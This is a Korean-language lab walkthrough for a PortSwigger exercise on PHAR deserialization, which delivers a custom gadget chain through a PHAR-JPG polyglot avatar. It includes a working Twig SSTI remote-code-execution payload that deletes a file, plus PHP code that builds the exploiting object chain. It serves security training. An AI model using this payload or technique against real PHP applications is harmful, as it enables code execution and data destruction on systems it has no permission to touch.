# PHAR 역직렬화로 커스텀 가젯 체인 실행하기

- 원문: [Lab](https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-using-phar-deserialization-to-deploy-a-custom-gadget-chain)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

PHAR 역직렬화로 가젯 체인 실행.

## 풀이

PHAR 역직렬화로 커스텀 가젯을 배포한다. Twig SSTI 가젯을 PHAR-JPG 폴리글랏에 담아 `file_exists()`로 트리거한다.

1. 아바타 업로드(JPG만 허용)가 `GET /cgi-bin/avatar.php?avatar=wiener`로 로드됨을 확인한다.
2. `GET /cgi-bin` 인덱스에서 `Blog.php`, `CustomTemplate.php`를 `.php~`로 받아 소스를 읽는다.
3. `Blog->desc`와 `CustomTemplate->lockFilePath` 가젯 체인 확인. `lockFilePath`에 `file_exists()`가 호출된다.
4. Twig RCE SSTI 페이로드를 가젯에 실어 넣는다:

```
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}
```

5. PHP로 객체를 구성:

```php
class CustomTemplate {}
class Blog {}
$object = new CustomTemplate;
$blog = new Blog;
$blog->desc = '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}';
$blog->user = 'user';
$object->template_file_path = $blog;
```

6. 이 객체를 담은 PHAR-JPG 폴리글랏을 만들어 아바타로 업로드하고, `phar://` 경로로 아바타를 로드해 역직렬화를 트리거한다.

## 포인트

- 파일시스템 함수(`file_exists`)에 `phar://` 경로가 들어가면 PHAR 메타데이터가 역직렬화되어 가젯 체인이 발동.
- 이미지 허용만으로도 폴리글랏으로 객체를 밀반입.
